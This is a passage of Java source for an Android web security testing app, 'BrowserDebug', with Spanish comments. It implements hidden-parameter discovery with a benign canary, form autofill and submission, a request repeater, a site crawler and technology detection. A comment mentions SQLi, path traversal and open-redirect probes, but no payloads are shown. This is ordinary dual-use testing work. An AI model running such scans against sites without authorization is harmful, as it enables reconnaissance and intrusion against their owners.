                if (paramMinerSource.size() >= PARAM_MINER_MAX_CANDIDATES) return;
                paramMinerAddCandidate(m.group(1), "bundle JS");
            }
        }
    }

    private void collectParamMinerCandidates() {
        // (a) visibles: query de la URL y cobertura ya descubierta.
        try {
            java.util.Set<String> q = Uri.parse(paramMinerUrl).getQueryParameterNames();
            if (q != null) paramMinerKnown.addAll(q);
        } catch (Exception ignored) { }
        paramMinerKnown.addAll(coverageGetParams);
        for (String f : coverageFormFields) {
            String[] parts = f.split("\\|");
            if (parts.length < 3 || parts[1].isEmpty()) continue;
            if ("POST".equals(parts[2])) paramMinerAddOmitted(parts[1] + " (formulario POST)");
            else paramMinerKnown.add(parts[1]);
        }
        // (b) red: nombres de la query de las peticiones registradas.
        // El registro no guarda cuerpos (ver cabecera v3.10), así que
        // de aquí solo salen nombres de query, no de cuerpos.
        java.util.ArrayList<String> records = new java.util.ArrayList<>();
        synchronized (networkRecords) { records.addAll(networkRecords); }
        synchronized (cdpNetworkRecords) { records.addAll(cdpNetworkRecords); }
        for (String rec : records) {
            for (String u : paramMinerUrlsIn(rec)) {
                String host = null;
                try { host = Uri.parse(u).getHost(); } catch (Exception ignored) { }
                if (host != null) paramMinerAllowedHosts.add(host);
                String src = host == null ? "red" : ("red: " + host);
                try {
                    java.util.Set<String> names = Uri.parse(u).getQueryParameterNames();
                    if (names != null) for (String n : names) paramMinerAddCandidate(n, src);
                } catch (Exception ignored) { }
            }
        }
        // (c) JSON visto por Cobertura (campos de scripts JSON).
        for (String j : coverageJsonFields) paramMinerAddCandidate(j, "JSON visto");
        // Descubrimiento en la página (formularios y JSON) vía JS.
        // User-Agent y cookies se capturan aquí, en el hilo principal:
        // llamar a métodos de WebView desde el hilo de fondo rompe.
        final String ua = webView.getSettings().getUserAgentString();
        final String cookies = android.webkit.CookieManager.getInstance().getCookie(paramMinerUrl);
        String js = "JSON.stringify((function(){"
                + "var out = {getParams: [], forms: [], jsonFields: []};"
                + "try { new URLSearchParams(location.search).forEach(function(v, k){ if (out.getParams.indexOf(k) < 0) out.getParams.push(k); }); } catch(e){}"
                + "for (var i = 0; i < document.forms.length; i++) { var f = document.forms[i]; var fs = [];"
                + "for (var j = 0; j < f.elements.length; j++) { var el = f.elements[j]; if (el.name) fs.push({name: el.name, method: (f.method || 'get').toLowerCase()}); }"
                + "out.forms.push(fs); }"
                + "try { document.querySelectorAll('script[type=\"application/json\"], script[type=\"application/ld+json\"]').forEach(function(s){ try { var o = JSON.parse(s.textContent); Object.keys(o).forEach(function(k){ if (out.jsonFields.indexOf(k) < 0) out.jsonFields.push(k); }); } catch(e){} }); } catch(e){}"
                + "return out; })())";
        webView.evaluateJavascript(js, value -> {
            if (!paramMinerRunning) return;
            try {
                org.json.JSONObject data = new org.json.JSONObject(unquote(value));
                org.json.JSONArray params = data.optJSONArray("getParams");
                if (params != null) for (int i = 0; i < params.length(); i++) { String p = params.optString(i); if (p != null && !p.isEmpty()) paramMinerKnown.add(p); }
                org.json.JSONArray forms = data.optJSONArray("forms");
                if (forms != null) {
                    for (int i = 0; i < forms.length(); i++) {
                        org.json.JSONArray fields = forms.optJSONArray(i);
                        if (fields == null) continue;
                        for (int j = 0; j < fields.length(); j++) {
                            org.json.JSONObject field = fields.optJSONObject(j);
                            if (field == null) continue;
                            String name = field.optString("name");
                            if (name == null || name.isEmpty()) continue;
                            if ("post".equals(field.optString("method", "get"))) paramMinerAddOmitted(name + " (formulario POST)");
                            else paramMinerKnown.add(name);
                        }
                    }
                }
                org.json.JSONArray jf = data.optJSONArray("jsonFields");
                if (jf != null) for (int i = 0; i < jf.length(); i++) paramMinerAddCandidate(jf.optString(i), "JSON visto");
            } catch (Exception ignored) { }
            // (c) bundles y (d) lista común se resuelven en el hilo de
            // fondo (descargan bundles), y ahí mismo se prueban.
            final String fUa = ua;
            final String fCookies = cookies;
            new Thread(() -> runParamMinerTests(fUa, fCookies)).start();
        });
    }

    private boolean paramMinerResponseChanged(int code, int len) {
        if (paramMinerBaselineCode < 0) return false;
        if (code != paramMinerBaselineCode) return true;
        int diff = Math.abs(len - paramMinerBaselineLen);
        int threshold = Math.max(64, paramMinerBaselineLen / 10);
        return diff > threshold;
    }

    private void runParamMinerTests(String ua, String cookies) {
        // (c) bundles JS: nombres en query, claves JSON y get/set.
        if (jsBundlesJson != null) {
            for (String bundleUrl : bundleUrls()) {
                if (!paramMinerRunning) break;
                if (paramMinerSource.size() >= PARAM_MINER_MAX_CANDIDATES) break;
                String src = fetchBundleText(bundleUrl);
                if (src == null) continue;
                paramMinerExtractBundleNames(src);
            }
        }
        // (d) lista corta embebida de nombres comunes.
        for (String n : PARAM_MINER_COMMON) {
            if (paramMinerSource.size() >= PARAM_MINER_MAX_CANDIDATES) break;
            paramMinerAddCandidate(n, "lista común");
        }
        final java.util.ArrayList<String> candidates = new java.util.ArrayList<>(paramMinerSource.keySet());
        if (candidates.isEmpty()) {
            runOnUiThread(() -> {
                paramMinerRunning = false;
                paramMinerStatus = "Param Miner: sin candidatos ocultos (todo lo visible ya se conoce y las demás fuentes no aportaron nombres nuevos en esta página).";
                termPrint("$ param-miner sin candidatos", Color.rgb(255, 205, 100));
                restorePanelAfterScan();
                if (activePanel.equals("PARAMMINER") || activePanel.equals("TERMINAL")) renderNow();
            });
            return;
        }
        paramMinerStatus = "Param Miner · canario «" + paramMinerCanary + "» · " + candidates.size() + " candidato(s) (máx. " + PARAM_MINER_MAX_CANDIDATES + ")" + (paramMinerOmitted > 0 ? " · " + paramMinerOmitted + " omitido(s) POST" : "") + " · línea base…";
        runOnUiThread(() -> { if (activePanel.equals("PARAMMINER") || activePanel.equals("TERMINAL")) renderNow(); });
        // Línea base: la página sin el parámetro.
        String[] base = fzzProbeTimed(paramMinerUrl, ua, cookies);
        if (!paramMinerRunning) return;
        if (base == null) {
            runOnUiThread(() -> {
                paramMinerRunning = false;
                paramMinerStatus = "Param Miner detenido: sin respuesta de línea base (timeout 10 s) en " + shortUrl(paramMinerUrl) + ".";
                termPrint("$ param-miner sin línea base", Color.rgb(255, 120, 120));
                restorePanelAfterScan();
                if (activePanel.equals("PARAMMINER") || activePanel.equals("TERMINAL")) renderNow();
            });
            return;
        }
        paramMinerBaselineCode = Integer.parseInt(base[0]);
        paramMinerBaselineLen = base[1].length();
        for (String name : candidates) {
            if (!paramMinerRunning) break;
            final String fName = name;
            final String fSource = paramMinerSource.get(name);
            String probeUrl = urlWithParam(paramMinerUrl, name, paramMinerCanary);
            String[] r = fzzProbeTimed(probeUrl, ua, cookies);
            paramMinerRequests++;
            if (r == null) {
                paramMinerResults.put(name, "SIN RESPUESTA — timeout 10 s");
                paramMinerEndpoint.put(name, probeUrl);
                paramMinerIgnored++;
                termPrint("$ param-miner «" + name + "» → sin respuesta", Color.rgb(255, 205, 100));
            } else {
                int code = Integer.parseInt(r[0]);
                String body = r[1];
                String evidence;
                String status;
                boolean reflected = body.contains(paramMinerCanary) || body.contains(Uri.encode(paramMinerCanary));
                if (reflected) {
                    evidence = snippetAround(body, paramMinerCanary);
                    if (evidence.isEmpty()) evidence = snippetAround(body, Uri.encode(paramMinerCanary));
                    status = "REFLEJADO — el canario aparece en la respuesta (HTTP " + code + ")";
                    paramMinerReflected++;
                    runOnUiThread(() -> {
                        String finding = "[MEDIO] Param Miner: parámetro oculto «" + fName + "» refleja el canario en " + shortUrl(paramMinerUrl) + " (fuente: " + fSource + ")";
                        paramMinerFindings.add(finding);
                        addScanFindingKeyed("paramminer|reflect|" + fName, finding);
                    });
                } else if (paramMinerResponseChanged(code, body.length())) {
                    // Confirmación: repetir la misma petición y exigir
                    // el mismo cambio (respuesta consistente, no ruido).
                    String[] r2 = fzzProbeTimed(probeUrl, ua, cookies);
                    paramMinerRequests++;
                    boolean confirmed = r2 != null && paramMinerResponseChanged(Integer.parseInt(r2[0]), r2[1].length());
                    if (confirmed) {
                        evidence = "HTTP base " + paramMinerBaselineCode + " → " + code + " · longitud base " + paramMinerBaselineLen + " B → " + body.length() + " B (confirmado al repetir)";
                        status = "ACEPTADO — la respuesta cambia de forma consistente al añadir el parámetro";
                        paramMinerAccepted++;
                        runOnUiThread(() -> {
                            String finding = "[MEDIO] Param Miner: parámetro oculto «" + fName + "» aceptado por el backend en " + shortUrl(paramMinerUrl) + " (fuente: " + fSource + ")";
                            paramMinerFindings.add(finding);
                            addScanFindingKeyed("paramminer|accepted|" + fName, finding);
                        });
                    } else {
                        evidence = "HTTP base " + paramMinerBaselineCode + " → " + code + " · longitud base " + paramMinerBaselineLen + " B → " + body.length() + " B (no se repitió al confirmar: ruido)";
                        status = "IGNORADO — cambio no consistente al repetir la petición";
                        paramMinerIgnored++;
                    }
                } else {
                    evidence = "HTTP " + code + " · longitud " + body.length() + " B (igual que la línea base " + paramMinerBaselineCode + " / " + paramMinerBaselineLen + " B)";
                    status = "IGNORADO — la respuesta no cambia al añadir el parámetro";
                    paramMinerIgnored++;
                }
                paramMinerResults.put(name, status);
                paramMinerEvidence.put(name, evidence);
                paramMinerEndpoint.put(name, probeUrl);
                termPrint("$ param-miner «" + name + "» → " + status.split(" — ")[0], status.startsWith("REFLEJADO") || status.startsWith("ACEPTADO") ? Color.rgb(255, 205, 100) : Color.rgb(215, 220, 230));
            }
            runOnUiThread(() -> { if (activePanel.equals("PARAMMINER") || activePanel.equals("TERMINAL") || activePanel.equals("REPORTE")) renderNow(); });
            try { Thread.sleep(PARAM_MINER_PAUSE_MS); } catch (InterruptedException ignored) { }
        }
        runOnUiThread(() -> {
            if (!paramMinerRunning) return;
            paramMinerRunning = false;
            paramMinerStatus = "Param Miner terminado · canario «" + paramMinerCanary + "» · candidatos: " + candidates.size()
                    + " · reflejados: " + paramMinerReflected + " · aceptados: " + paramMinerAccepted
                    + " · ignorados: " + paramMinerIgnored + " · omitidos POST: " + paramMinerOmitted
                    + " · peticiones: " + paramMinerRequests;
            termPrint("$ param-miner terminado · reflejados " + paramMinerReflected + " · aceptados " + paramMinerAccepted + " · ignorados " + paramMinerIgnored, paramMinerReflected + paramMinerAccepted > 0 ? Color.rgb(255, 205, 100) : Color.rgb(105, 205, 150));
            restorePanelAfterScan();
            if (activePanel.equals("PARAMMINER") || activePanel.equals("TERMINAL") || activePanel.equals("REPORTE")) renderNow();
        });
    }

    private String buildParamMinerReportText() {
        StringBuilder out = new StringBuilder();
        out.append("BrowserDebug · reporte Param Miner v3.10\n");
        out.append("URL: ").append(paramMinerUrl == null ? "sin página" : paramMinerUrl).append("\n");
        out.append("Fecha: ").append(new java.text.SimpleDateFormat("yyyy-MM-dd HH:mm", java.util.Locale.US).format(new java.util.Date())).append("\n");
        out.append("Canario aleatorio: ").append(paramMinerCanary == null ? "-" : paramMinerCanary).append("\n");
        out.append("Línea base: HTTP ").append(paramMinerBaselineCode).append(" · ").append(paramMinerBaselineLen).append(" B\n");
        out.append("Resumen: candidatos ").append(paramMinerSource.size()).append(" · reflejados ").append(paramMinerReflected)
           .append(" · aceptados ").append(paramMinerAccepted).append(" · ignorados ").append(paramMinerIgnored)
           .append(" · omitidos POST ").append(paramMinerOmitted).append(" · peticiones ").append(paramMinerRequests).append("\n\n");
        out.append("Por parámetro:\n");
        for (java.util.Map.Entry<String, String> e : paramMinerResults.entrySet()) {
            String s = paramMinerSource.get(e.getKey());
            out.append("• ").append(e.getKey()).append(" [").append(s == null ? "?" : s).append("]: ").append(e.getValue()).append("\n");
            out.append("  endpoint: ").append(paramMinerEndpoint.get(e.getKey())).append("\n");
            String ev = paramMinerEvidence.get(e.getKey());
            if (ev != null) out.append("  evidencia: ").append(ev).append("\n");
        }
        if (!paramMinerOmittedList.isEmpty()) {
            out.append("\nOmitidos (POST, no enviados):\n");
            for (String o : paramMinerOmittedList) out.append("• ").append(o).append("\n");
        }
        if (!paramMinerFindings.isEmpty()) {
            out.append("\nHallazgos:\n");
            for (String f : paramMinerFindings) out.append("• ").append(f).append("\n");
        }
        out.append("\nNota: solo GET contra la página actual con un canario benigno; no se enviaron formularios POST, de pago ni de login, y no se modificó nada en el backend.\n");
        return out.toString();
    }

    private String buildParamMinerReportJson() {
        try {
            org.json.JSONObject root = new org.json.JSONObject();
            root.put("app", "BrowserDebug");
            root.put("version", "3.10");
            root.put("tool", "param-miner");
            root.put("url", paramMinerUrl == null ? "" : paramMinerUrl);
            root.put("date", new java.text.SimpleDateFormat("yyyy-MM-dd HH:mm", java.util.Locale.US).format(new java.util.Date()));
            root.put("canary", paramMinerCanary == null ? "" : paramMinerCanary);
            org.json.JSONObject baseline = new org.json.JSONObject();
            baseline.put("code", paramMinerBaselineCode);
            baseline.put("length", paramMinerBaselineLen);
            root.put("baseline", baseline);
            org.json.JSONObject summary = new org.json.JSONObject();
            summary.put("candidates", paramMinerSource.size());
            summary.put("reflected", paramMinerReflected);
            summary.put("accepted", paramMinerAccepted);
            summary.put("ignored", paramMinerIgnored);
            summary.put("omittedPost", paramMinerOmitted);
            summary.put("requests", paramMinerRequests);
            root.put("summary", summary);
            org.json.JSONArray results = new org.json.JSONArray();
            for (java.util.Map.Entry<String, String> e : paramMinerResults.entrySet()) {
                org.json.JSONObject row = new org.json.JSONObject();
                row.put("name", e.getKey());
                row.put("source", paramMinerSource.get(e.getKey()) == null ? "" : paramMinerSource.get(e.getKey()));
                row.put("status", e.getValue());
                row.put("endpoint", paramMinerEndpoint.get(e.getKey()) == null ? "" : paramMinerEndpoint.get(e.getKey()));
                if (paramMinerEvidence.get(e.getKey()) != null) row.put("evidence", paramMinerEvidence.get(e.getKey()));
                results.put(row);
            }
            root.put("results", results);
            org.json.JSONArray omitted = new org.json.JSONArray();
            for (String o : paramMinerOmittedList) omitted.put(o);
            root.put("omittedPost", omitted);
            org.json.JSONArray findings = new org.json.JSONArray();
            for (String f : paramMinerFindings) findings.put(f);
            root.put("findings", findings);
            return root.toString(2);
        } catch (Exception e) { return "{\"error\":\"no se pudo generar el JSON: " + e.getMessage() + "\"}"; }
    }

    private void exportParamMinerReport(boolean asJson) {
        String text = asJson ? buildParamMinerReportJson() : buildParamMinerReportText();
        Intent intent = new Intent(Intent.ACTION_SEND);
        intent.setType("text/plain");
        intent.putExtra(Intent.EXTRA_SUBJECT, "BrowserDebug · reporte Param Miner v3.10");
        intent.putExtra(Intent.EXTRA_TEXT, text);
        startActivity(Intent.createChooser(intent, "Exportar reporte Param Miner (" + (asJson ? "json" : "txt") + ")"));
    }

    private void showAutofillSection() {
        addPanelText("Llena los formularios de la página sin escribir a mano: con el canario para probar reflejos, o con datos de prueba realistas según el tipo de campo.", Color.LTGRAY);
        addPanelButton("Llenar formularios con el canario", v -> autofillForms(true));
        addPanelButton("Llenar formularios con datos de prueba", v -> autofillForms(false));
        addPanelButton("Llenar y enviar el primer formulario (canario)", v -> autofillAndSubmitFirstForm());
        if (autofillResults != null) addPanelText(autofillResults, Color.rgb(215, 220, 230));
    }

    private void autofillForms(boolean useCanary) {
        String token = useCanary ? canaryToken.trim() : null;
        if (useCanary && (token == null || token.isEmpty())) { Toast.makeText(this, "Escribe un canario primero", Toast.LENGTH_SHORT).show(); return; }
        final String fToken = token;
        String js = "JSON.stringify((function(){"
                + "var n = 0;"
                + "for (var i = 0; i < document.forms.length; i++) {"
                + "var f = document.forms[i];"
                + "for (var j = 0; j < f.elements.length; j++) {"
                + "var el = f.elements[j];"
                + "if (!el.name || el.disabled || el.readOnly) continue;"
                + "var tag = el.tagName; var type = (el.type || '').toLowerCase();"
                + "if (tag === 'SELECT') { if (el.options.length > 1) { el.selectedIndex = 1; n++; } continue; }"
                + "if (type === 'checkbox' || type === 'radio') { if (!el.checked) { el.checked = true; n++; } continue; }"
                + "if (type === 'submit' || type === 'button' || type === 'hidden' || type === 'file') continue;"
                + "var name = el.name.toLowerCase();"
                + "var value = " + (useCanary ? org.json.JSONObject.quote(token) : "null") + ";"
                + "if (value === null) {"
                + "if (type === 'email' || name.indexOf('mail') >= 0) value = 'prueba@example.com';"
                + "else if (type === 'password' || name.indexOf('pass') >= 0) value = 'Prueba123!';"
                + "else if (type === 'tel' || name.indexOf('tel') >= 0 || name.indexOf('phone') >= 0) value = '5551234567';"
                + "else if (type === 'number' || type === 'range') value = '123';"
                + "else if (type === 'date') value = '2026-01-15';"
                + "else if (type === 'url' || name.indexOf('url') >= 0 || name.indexOf('web') >= 0) value = 'https://example.com';"
                + "else if (name.indexOf('nombre') >= 0 || name.indexOf('name') >= 0) value = 'Prueba Usuario';"
                + "else if (tag === 'TEXTAREA') value = 'Texto de prueba para el formulario.';"
                + "else value = 'prueba';"
                + "}"
                + "el.value = value; n++;"
                + "}"
                + "}"
                + "return {forms: document.forms.length, fields: n};"
                + "})())";
        webView.evaluateJavascript(js, value -> {
            try {
                org.json.JSONObject data = new org.json.JSONObject(unquote(value));
                autofillResults = "Autollenado: " + data.optInt("fields") + " campos en " + data.optInt("forms") + " formulario(s)" + (useCanary ? " con el canario «" + fToken + "»." : " con datos de prueba.");
            } catch (Exception e) {
                autofillResults = "No se pudo llenar los formularios.";
            }
            if (activePanel.equals("OWASP")) renderNow();
        });
    }

    private void autofillAndSubmitFirstForm() {
        if (!checkCanary()) return;
        autofillResults = "Primer formulario llenado con el canario y enviado. El reflejo aparecerá en la sección Canario.";
        armPendingTest("canary:form", "canary");
        String js = "(function(){if (!document.forms.length) return 'sin formularios';"
                + "var f = document.forms[0];"
                + "for (var i = 0; i < f.elements.length; i++) { var el = f.elements[i]; if (el.name && (el.tagName === 'INPUT' || el.tagName === 'TEXTAREA') && el.type !== 'submit' && el.type !== 'button' && el.type !== 'checkbox' && el.type !== 'radio' && el.type !== 'hidden' && el.type !== 'file') { el.value = " + org.json.JSONObject.quote(canaryToken.trim()) + "; } }"
                + "f.submit(); return 'ok';})()";
        webView.evaluateJavascript(js, value -> {
            if ("sin formularios".equals(unquote(value))) {
                coveragePendingTest = null;
                coveragePendingKind = null;
                autofillResults = "La página no tiene formularios.";
                if (activePanel.equals("OWASP")) renderNow();
            }
        });
        renderNow();
    }

    private void repeaterTestWith(String value, boolean asBody) {
        if (value == null || value.isEmpty()) { Toast.makeText(this, "No hay valor para probar", Toast.LENGTH_SHORT).show(); return; }
        if (asBody) {
            repeaterBody = value;
            String m = repeaterMethod == null ? "" : repeaterMethod.trim().toUpperCase(java.util.Locale.ROOT);
            if (!m.equals("POST") && !m.equals("PUT") && !m.equals("PATCH")) repeaterMethod = "POST";
        } else {
            String base = repeaterUrl == null ? "" : repeaterUrl.trim();
            if (base.isEmpty()) { Toast.makeText(this, "Escribe una URL primero", Toast.LENGTH_SHORT).show(); return; }
            if (!base.matches("^[a-zA-Z][a-zA-Z0-9+.-]*://.*")) base = "https://" + base;
            int q = base.indexOf('?');
            if (q >= 0) base = base.substring(0, q);
            repeaterUrl = base;
            repeaterParams.clear();
            repeaterParams.add(new String[]{"q", value});
        }
        sendRepeaterRequest();
    }

    // Parámetros del Repetidor (v2.1). La URL queda en su campo sin
    // consulta y los parámetros viven en filas editables nombre/valor;
    // al enviar se reconstruye la URL con los parámetros codificados.
    // Al tocar una petición del registro de red, su método y su URL se
    // cargan, su consulta se parte en parámetros editables y la petición
    // se ejecuta de inmediato.
    private EditText paramEditText(String text, String hint) {
        EditText input = new EditText(this);
        input.setSingleLine(true);
        input.setTextColor(Color.WHITE);
        input.setHintTextColor(Color.LTGRAY);
        input.setHint(hint);
        input.setTextSize(12);
        input.setPadding(dp(8), dp(6), dp(8), dp(6));
        input.setBackgroundColor(Color.rgb(43, 48, 58));
        input.setText(text == null ? "" : text);
        return input;
    }

    private String buildRepeaterUrl(String url) {
        if (repeaterParams == null || repeaterParams.isEmpty()) return url;
        int q = url.indexOf('?');
        String base = q >= 0 ? url.substring(0, q) : url;
        int h = base.indexOf('#');
        if (h >= 0) base = base.substring(0, h);
        StringBuilder out = new StringBuilder(base);
        boolean first = true;
        for (String[] p : repeaterParams) {
            try {
                out.append(first ? '?' : '&');
                first = false;
                out.append(java.net.URLEncoder.encode(p[0] == null ? "" : p[0], "UTF-8"));
                out.append('=');
                out.append(java.net.URLEncoder.encode(p[1] == null ? "" : p[1], "UTF-8"));
            } catch (Exception ignored) { }
        }
        return out.toString();
    }

    private void loadRecentRequest(String method, String url) {
        repeaterMethod = method;
        repeaterParams.clear();
        String full = url == null ? "" : url;
        if (!full.matches("^[a-zA-Z][a-zA-Z0-9+.-]*://.*")) full = "https://" + full;
        int q = full.indexOf('?');
        if (q >= 0) {
            repeaterUrl = full.substring(0, q);
            String query = full.substring(q + 1);
            int h = query.indexOf('#');
            if (h >= 0) query = query.substring(0, h);
            for (String pair : query.split("&")) {
                if (pair.isEmpty()) continue;
                int eq = pair.indexOf('=');
                try {
                    String name = eq >= 0 ? java.net.URLDecoder.decode(pair.substring(0, eq), "UTF-8") : java.net.URLDecoder.decode(pair, "UTF-8");
                    String value = eq >= 0 ? java.net.URLDecoder.decode(pair.substring(eq + 1), "UTF-8") : "";
                    repeaterParams.add(new String[]{name, value});
                } catch (Exception ignored) { }
            }
        } else {
            repeaterUrl = full;
        }
    }

    private void loadParamsFromUrl() {
        String raw = repeaterUrl == null ? "" : repeaterUrl.trim();
        if (raw.isEmpty()) { Toast.makeText(this, "Escribe una URL primero", Toast.LENGTH_SHORT).show(); return; }
        if (!raw.matches("^[a-zA-Z][a-zA-Z0-9+.-]*://.*")) raw = "https://" + raw;
        repeaterParams.clear();
        int q = raw.indexOf('?');
        if (q >= 0) {
            repeaterUrl = raw.substring(0, q);
            String query = raw.substring(q + 1);
            int h = query.indexOf('#');
            if (h >= 0) query = query.substring(0, h);
            for (String pair : query.split("&")) {
                if (pair.isEmpty()) continue;
                int eq = pair.indexOf('=');
                try {
                    String name = eq >= 0 ? java.net.URLDecoder.decode(pair.substring(0, eq), "UTF-8") : java.net.URLDecoder.decode(pair, "UTF-8");
                    String value = eq >= 0 ? java.net.URLDecoder.decode(pair.substring(eq + 1), "UTF-8") : "";
                    repeaterParams.add(new String[]{name, value});
                } catch (Exception ignored) { }
            }
            Toast.makeText(this, repeaterParams.size() + " parámetro(s) cargado(s)", Toast.LENGTH_SHORT).show();
        } else {
            Toast.makeText(this, "La URL no tiene parámetros", Toast.LENGTH_SHORT).show();
        }
        renderNow();
    }

    // Recon, Reporte, Intruso y sondas ampliadas del escaneo (v3.0).
    // Recon agrupa DNS, mapa del sitio, tecnologías y almacenamiento del
    // sitio; Reporte reúne los hallazgos del escaneo y del Intruso. El
    // Intruso ataca un parámetro de la URL del Repetidor con una lista de
    // payloads y compara cada respuesta con la original. Las sondas del
    // escaneo prueban SQLi, path traversal y redirección abierta con
    // peticiones directas y buscan firmas de error en el cuerpo.
    private void reconSection(String key, String title) {
        addPanelButton((reconExpanded.contains(key) ? "▼ " : "▶ ") + title, v -> {
            if (reconExpanded.contains(key)) reconExpanded.remove(key); else reconExpanded.add(key);
            renderNow();
        });
    }

    private void showReconPanel() {
        addPanelText("Recon · reconocimiento del sitio", NEON_BLUE_HEADING);
        addPanelText("DNS, mapa del sitio, tecnologías y almacenamiento. Toca cada sección para desplegarla.", Color.LTGRAY);
        reconSection("DNS", "DNS · dominio y hosts");
        if (reconExpanded.contains("DNS")) showDnsPanel();
        reconSection("MAPA", "Mapa del sitio · rastreador");
        if (reconExpanded.contains("MAPA")) showCrawlSection();
        reconSection("TEC", "Tecnologías · servidor y stack");
        if (reconExpanded.contains("TEC")) showTechSection();
        reconSection("DATOS", "Almacenamiento del sitio");
        if (reconExpanded.contains("DATOS")) {
            addPanelText("Almacenamiento del dominio actual", Color.LTGRAY);
            addPanelButton("Ver localStorage y sessionStorage", v -> inspectStorage());
            addPanelButton("Borrar almacenamiento y cookies de este sitio", v -> clearSiteData());
        }
        reconSection("TLS", "TLS y certificado · conexión directa");
        if (reconExpanded.contains("TLS")) showTlsSection();
    }

    private void showTlsSection() {
        addPanelText("Abre una conexión TCP/TLS directa con el servidor de la página actual (sin pasar por el WebView) y muestra la versión TLS, el cifrado y la cadena de certificados: sujeto, emisor, validez y huella SHA-256. No descifra el tráfico del WebView: eso exige un proxy con una CA instalada por el usuario (como el Burp de PC).", Color.LTGRAY);
        addPanelButton(tlsChecking ? "Inspeccionando TLS…" : "Inspeccionar TLS de la página actual", v -> inspectTls());
        if (tlsResults != null) addPanelText(tlsResults, Color.rgb(215, 220, 230));
    }

    private void showCrawlSection() {
        addPanelText("Recorre los enlaces del mismo dominio (profundidad 2, máx. 30 URLs) y lista cada URL con su estado. Toca una URL para abrirla en el navegador y probarla.", Color.LTGRAY);
        addPanelButton(crawlRunning ? "Detener rastreo" : "Explorar sitio", v -> { if (crawlRunning) crawlRunning = false; else crawlSite(); });
        if (crawlStatus != null) addPanelText(crawlStatus, Color.WHITE);
        if (!crawlResults.isEmpty()) {
            for (String[] row : crawlResults) {
                final String url = row[0];
                addPanelButton(row[1] + "  " + shortUrl(url), v -> navigate(url));
            }
        }
    }

    private void crawlSite() {
        String start = webView.getUrl();
        if (start == null) { Toast.makeText(this, "Carga una página primero", Toast.LENGTH_SHORT).show(); return; }
        crawlRunning = true;
        crawlResults.clear();
        crawlStatus = "Rastreando " + shortUrl(start) + "…";
        renderNow();
        final String startUrl = start;
        final String ua = webView.getSettings().getUserAgentString();
        termPrint("$ mapa " + shortUrl(startUrl), NEON_BLUE);
        new Thread(() -> {
            java.util.LinkedHashSet<String> visited = new java.util.LinkedHashSet<>();
            java.util.ArrayDeque<String[]> queue = new java.util.ArrayDeque<>();
            queue.add(new String[]{startUrl, "0"});
            String host;
            try { host = new java.net.URL(startUrl).getHost(); } catch (Exception e) { host = ""; }
            final String fHost = host;
            while (crawlRunning && !queue.isEmpty() && visited.size() < 30) {
                String[] item = queue.poll();
                String url = item[0];
                int depth = Integer.parseInt(item[1]);
                if (visited.contains(url)) continue;
                visited.add(url);
                int code = -1;
                String body = "";
                java.net.HttpURLConnection conn = null;
                try {
                    conn = (java.net.HttpURLConnection) new java.net.URL(url).openConnection();
                    conn.setConnectTimeout(6000);
                    conn.setReadTimeout(8000);
                    conn.setRequestProperty("User-Agent", ua);
                    conn.setInstanceFollowRedirects(true);
                    code = conn.getResponseCode();
                    java.io.InputStream in;
                    try { in = conn.getInputStream(); } catch (Exception e) { in = conn.getErrorStream(); }
                    if (in != null) {
                        java.io.ByteArrayOutputStream buf = new java.io.ByteArrayOutputStream();
                        byte[] chunk = new byte[8192];
                        int read, total = 0;
                        while ((read = in.read(chunk)) != -1 && total < 256 * 1024) { buf.write(chunk, 0, read); total += read; }
                        in.close();
                        body = new String(buf.toByteArray(), java.nio.charset.StandardCharsets.UTF_8);
                    }
                } catch (Exception ignored) { } finally { if (conn != null) conn.disconnect(); }
                final int fCode = code;
                final String fUrl = url;
                runOnUiThread(() -> {
                    crawlResults.add(new String[]{fUrl, fCode < 0 ? "sin respuesta" : ("HTTP " + fCode)});
                    termPrint("  " + fUrl + " → " + (fCode < 0 ? "sin respuesta" : ("HTTP " + fCode)), fCode == 200 ? Color.rgb(215, 220, 230) : Color.rgb(255, 205, 100));
                    crawlStatus = "Rastreadas " + crawlResults.size() + " URLs…";
                    if (activePanel.equals("RECON")) renderNow();
                });
                if (depth < 2 && code == 200 && !body.isEmpty()) {
                    java.util.regex.Matcher m = java.util.regex.Pattern.compile("(?:href|action)\\s*=\\s*[\"']([^\"'#>]+)[\"']").matcher(body);
                    while (m.find() && queue.size() < 60) {
                        try {
                            java.net.URL abs = new java.net.URL(new java.net.URL(url), m.group(1));
                            if (!"http".equals(abs.getProtocol()) && !"https".equals(abs.getProtocol())) continue;
                            if (!host.equals(abs.getHost())) continue;
                            String clean = abs.toString().split("#")[0];
                            if (!visited.contains(clean)) queue.add(new String[]{clean, String.valueOf(depth + 1)});
                        } catch (Exception ignored) { }
                    }
                }
                try { Thread.sleep(400); } catch (InterruptedException ignored) { }
            }
            crawlRunning = false;
            runOnUiThread(() -> {
                crawlStatus = "Rastreo terminado: " + crawlResults.size() + " URLs del dominio " + fHost + ".";
                termPrint("$ mapa terminado: " + crawlResults.size() + " URLs", Color.rgb(105, 205, 150));
                if (activePanel.equals("RECON")) renderNow();
            });
        }).start();
    }

    private void showTechSection() {
        addPanelText("Detecta el servidor, el framework y las librerías por las cabeceras y el HTML de la página actual.", Color.LTGRAY);
        addPanelButton(techAnalyzing ? "Analizando…" : "Detectar tecnologías", v -> detectTech());
        if (techResults != null) addPanelText(techResults, Color.rgb(215, 220, 230));
    }

    private void detectTech() {
        String url = webView.getUrl();
        if (url == null) { Toast.makeText(this, "Carga una página primero", Toast.LENGTH_SHORT).show(); return; }
        if (techAnalyzing) return;
        techAnalyzing = true;
        techResults = "Analizando " + shortUrl(url) + "…";
        renderNow();
        final String target = url;
        final String ua = webView.getSettings().getUserAgentString();
        termPrint("$ tecnologias " + shortUrl(target), NEON_BLUE);
        new Thread(() -> {
            String server = null, poweredBy = null, generator = null;
            java.util.ArrayList<String> libs = new java.util.ArrayList<>();
            String error = null;
            java.net.HttpURLConnection conn = null;
            try {
                conn = (java.net.HttpURLConnection) new java.net.URL(target).openConnection();
                conn.setConnectTimeout(8000);
                conn.setReadTimeout(10000);
                conn.setRequestProperty("User-Agent", ua);
                conn.setInstanceFollowRedirects(true);
                conn.connect();
                java.util.Map<String, java.util.List<String>> headers = conn.getHeaderFields();
                if (headers != null) {
                    for (java.util.Map.Entry<String, java.util.List<String>> e : headers.entrySet()) {
                        if (e.getKey() == null || e.getValue().isEmpty()) continue;
                        String k = e.getKey().toLowerCase(java.util.Locale.ROOT);
                        if (k.equals("server")) server = e.getValue().get(0);
                        else if (k.equals("x-powered-by")) poweredBy = e.getValue().get(0);
                    }
                }
                java.io.InputStream in;
